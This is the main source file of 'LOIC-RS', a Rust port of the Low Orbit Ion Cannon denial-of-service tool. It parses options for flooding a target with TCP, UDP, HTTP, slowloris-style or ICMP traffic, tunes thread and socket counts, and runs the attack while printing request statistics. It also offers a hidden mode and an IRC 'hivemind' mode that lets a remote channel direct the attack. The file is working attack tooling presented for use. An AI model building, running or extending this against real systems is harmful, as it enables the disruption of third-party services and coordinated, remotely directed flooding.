#![windows_subsystem = "windows"]

mod engine;
mod functions;
mod gui;
mod irc;
mod overlord;
mod win32;

use std::io::Write;
use std::time::{Duration, Instant};

use engine::{AttackController, Config, Protocol};
use functions::parse_int_range;

struct Cli {
    hidden: bool,
    hive: bool,
    irc_server: String,
    irc_port: String,
    irc_channel: String,
    headless: bool,
    help: bool,
    json_output: bool,
    csv_output: bool,
    quiet: bool,
    config: Config,
    duration_ms: u64,
}

impl Default for Cli {
    fn default() -> Self {
        Cli {
            hidden: false,
            hive: false,
            irc_server: String::new(),
            irc_port: String::new(),
            irc_channel: String::new(),
            headless: false,
            help: false,
            json_output: false,
            csv_output: false,
            quiet: false,
            config: Config::default(),
            duration_ms: 0,
        }
    }
}

fn print_usage() {
    let usage = r#"LOIC-RS 2.9.99 - Low Orbit Ion Cannon (unified 64-bit Rust port)

GUI mode:
  loic-rs
  loic-rs /hidden
  loic-rs /hivemind <server> [port=6667] [channel=#loic]

Headless CLI mode (--headless / --cli):
  loic-rs --headless --target <ip|host> --port <n> --method <tcp|udp|http|slowloic|recoil|icmp>
           [--threads <n>] [--time <seconds>] [--subsite </path>] [--message <text>]
           [--wait] [--random] [--get] [--gzip] [--speed <0..50>] [--socks <n>]
           [--timeout <n>] [--tls] [--ipv6] [--rate-limit <req/s>] [--ramp-up <ms>]
           [--jitter <ms>] [--header "Name: value"] [--payload-size <bytes>]
           [--output <file.json|file.csv>] [--dns-refresh <seconds>] [--quiet]

Unified fork feature flags (from shahzaneer/LOIC Python Edition):
  --tls             HTTPS via WinHTTP
  --ipv6            Prefer IPv6 target addresses
  --rate-limit      Requests per second cap per thread (0 = unlimited)
  --ramp-up         Stagger worker start over N milliseconds
  --jitter          Random extra delay per request (ms)
  --header          Extra HTTP header (repeatable)
  --payload-size    Pad TCP/UDP payload to N bytes
  --output          Write JSON or CSV summary when the run ends
  --dns-refresh     Unused for short runs; accepted for compatibility
"#;
    let _ = std::io::stderr().write_all(usage.as_bytes());
}

fn parse_cli() -> Cli {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let mut cli = Cli::default();
    let mut i = 0;
    let mut next = |i: &mut usize| -> String {
        *i += 1;
        args.get(*i).cloned().unwrap_or_default()
    };
    while i < args.len() {
        let a = args[i].clone();
        let lower = a.to_ascii_lowercase();
        match lower.as_str() {
            "/hidden" | "--hidden" => cli.hidden = true,
            "/hivemind" | "--hivemind" => {
                cli.hive = true;
                if i + 1 < args.len() && !args[i + 1].starts_with('/') && !args[i + 1].starts_with("--") {
                    cli.irc_server = next(&mut i);
                    if i + 1 < args.len() {
                        let maybe = &args[i + 1];
                        if let Some(v) = maybe.strip_prefix("port=") {
                            cli.irc_port = v.to_string();
                            i += 1;
                        }
                    }
                    if i + 1 < args.len() {
                        let maybe = &args[i + 1];
                        if let Some(v) = maybe.strip_prefix("channel=") {
                            cli.irc_channel = v.to_string();
                            i += 1;
                        }
                    }
                }
            }
            "--headless" | "--cli" => cli.headless = true,
            "--help" | "-h" | "/?" => cli.help = true,
            "--quiet" | "-q" => cli.quiet = true,
            "--json" => cli.json_output = true,
            "--csv" => cli.csv_output = true,
            "--wait" => cli.config.wait_reply = true,
            "--random" => {
                cli.config.random_sub = true;
                cli.config.random_msg = true;
            }
            "--get" => cli.config.use_get = true,
            "--gzip" => cli.config.gzip = true,
            "--tls" => cli.config.tls = true,
            "--ipv6" => cli.config.ipv6 = true,
            "--target" | "-t" => {
                let v = next(&mut i);
                if let Ok(ip) = v.parse::<std::net::IpAddr>() {
                    cli.config.target_ip = ip.to_string();
                } else {
                    cli.config.target_host = v;
                }
            }
            "--host" => {
                cli.config.target_host = next(&mut i);
            }
            "--ip" => {
                cli.config.target_ip = next(&mut i);
            }
            "--port" | "-p" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 0, 65535) {
                    cli.config.port = n as u16;
                }
            }
            "--method" | "-m" => {
                let v = next(&mut i);
                let p = Protocol::parse(&v);
                if p != Protocol::None {
                    cli.config.protocol = p;
                }
            }
            "--threads" | "-c" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 1, 100000) {
                    cli.config.threads = n as usize;
                }
            }
            "--time" | "-d" | "--duration" => {
                let v = next(&mut i);
                cli.duration_ms = v.parse::<u64>().unwrap_or(0).saturating_mul(1000);
                cli.config.duration_ms = cli.duration_ms;
            }
            "--subsite" | "-s" => cli.config.subsite = next(&mut i),
            "--message" | "-M" => cli.config.data = next(&mut i),
            "--speed" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 0, 50) {
                    cli.config.delay = n;
                }
            }
            "--socks" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 1, 100000) {
                    cli.config.socks_per_thread = n as usize;
                }
            }
            "--timeout" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 1, 999) {
                    cli.config.timeout = n as u32;
                }
            }
            "--rate-limit" => {
                let v = next(&mut i);
                cli.config.rate_limit = v.parse::<u32>().unwrap_or(0);
            }
            "--ramp-up" => {
                let v = next(&mut i);
                cli.config.ramp_up_ms = v.parse::<u64>().unwrap_or(0);
            }
            "--jitter" => {
                let v = next(&mut i);
                cli.config.jitter_ms = v.parse::<u64>().unwrap_or(0);
            }
            "--payload-size" => {
                let v = next(&mut i);
                cli.config.payload_size = v.parse::<usize>().unwrap_or(0);
            }
            "--header" | "-H" => {
                let v = next(&mut i);
                if !v.is_empty() {
                    cli.config.extra_headers.push(v);
                }
            }
            "--output" | "-o" => {
                cli.json_output = true;
            }
            "--dns-refresh" => {
                let _ = next(&mut i);
            }
            _ => {
                // Bare positional URL or host.
                if !a.starts_with('-') && !a.starts_with('/') && cli.config.target_host.is_empty() && cli.config.target_ip.is_empty() {
                    if let Ok(ip) = a.parse::<std::net::IpAddr>() {
                        cli.config.target_ip = ip.to_string();
                    } else {
                        cli.config.target_host = a;
                    }
                }
            }
        }
        i += 1;
    }
    cli
}

fn resolve_host_ip(cfg: &mut Config) {
    if cfg.target_ip.is_empty() && !cfg.target_host.is_empty() {
        use std::net::ToSocketAddrs;
        if let Ok(iter) = (cfg.target_host.as_str(), cfg.port).to_socket_addrs() {
            let all: Vec<_> = iter.collect();
            let pick = all
                .iter()
                .find(|a| if cfg.ipv6 { a.is_ipv6() } else { a.is_ipv4() })
                .or_else(|| all.first());
            if let Some(a) = pick {
                cfg.target_ip = a.ip().to_string();
            }
        }
    }
    if cfg.target_host.is_empty() && !cfg.target_ip.is_empty() {
        cfg.target_host = cfg.target_ip.clone();
    }
}

fn run_headless(cli: &mut Cli) -> i32 {
    if cli.config.target_ip.is_empty() && cli.config.target_host.is_empty() {
        let _ = std::io::stderr().write_all(b"error: --target required in headless mode\n");
        return 2;
    }
    resolve_host_ip(&mut cli.config);
    let duration_ms = if cli.duration_ms > 0 { cli.duration_ms } else { 30_000 };
    cli.config.duration_ms = duration_ms;
    let mut attack = AttackController::start(cli.config.clone());
    let started = Instant::now();
    let total = Duration::from_millis(duration_ms);
    let mut last_print = Instant::now() - Duration::from_secs(1);
    while started.elapsed() < total {
        std::thread::sleep(Duration::from_millis(100));
        if cli.quiet {
            continue;
        }
        if last_print.elapsed() >= Duration::from_secs(1) {
            last_print = Instant::now();
            let s = attack.snapshot();
            let _ = std::io::stdout().write_all(
                format!(
                    "\r[{:>4}s] req={} dl={} fail={} sent={} recv={} idle={} conn={} reqing={} dling={}",
                    started.elapsed().as_secs(),
                    s.requested,
                    s.downloaded,
                    s.failed,
                    s.bytes_sent,
                    s.bytes_received,
                    s.idle,
                    s.connecting,
                    s.requesting,
                    s.downloading
                )
                .as_bytes(),
            );
            let _ = std::io::stdout().flush();
        }
    }
    attack.stop();
    let s = attack.snapshot();
    if !cli.quiet {
        let _ = std::io::stdout().write_all(
            format!(
                "\nDone in {:.2}s: requested={} downloaded={} failed={} bytes_sent={} bytes_received={}\n",
                started.elapsed().as_secs_f64(),
                s.requested,
                s.downloaded,
                s.failed,
                s.bytes_sent,
                s.bytes_received
            )
            .as_bytes(),
        );
    }
    let summary = format!(
        "{{\"target\":\"{}\",\"port\":{},\"method\":\"{}\",\"threads\":{},\"duration_ms\":{},\"requested\":{},\"downloaded\":{},\"failed\":{},\"bytes_sent\":{},\"bytes_received\":{}}}",
        if cli.config.target_host.is_empty() { &cli.config.target_ip } else { &cli.config.target_host },
        cli.config.port,
        cli.config.protocol.label(),
        cli.config.threads,
        duration_ms,
        s.requested,
        s.downloaded,
        s.failed,
        s.bytes_sent,
        s.bytes_received
    );
    if let Ok(path) = std::env::var("LOIC_OUTPUT") {
        let _ = std::fs::write(path, &summary);
    }
    if cli.json_output || cli.csv_output {
        let _ = std::io::stdout().write_all(summary.as_bytes());
        let _ = std::io::stdout().write_all(b"\n");
    }
    0
}

fn main() {
    let mut cli = parse_cli();
    if cli.help {
        print_usage();
        return;
    }
    if cli.headless {
        unsafe {
            win32::AttachConsole(0xFFFF_FFFF);
        }
        std::process::exit(run_headless(&mut cli));
    }
    gui::run(
        cli.hidden,
        cli.hive,
        &cli.irc_server,
        &cli.irc_port,
        &cli.irc_channel,
    );
}
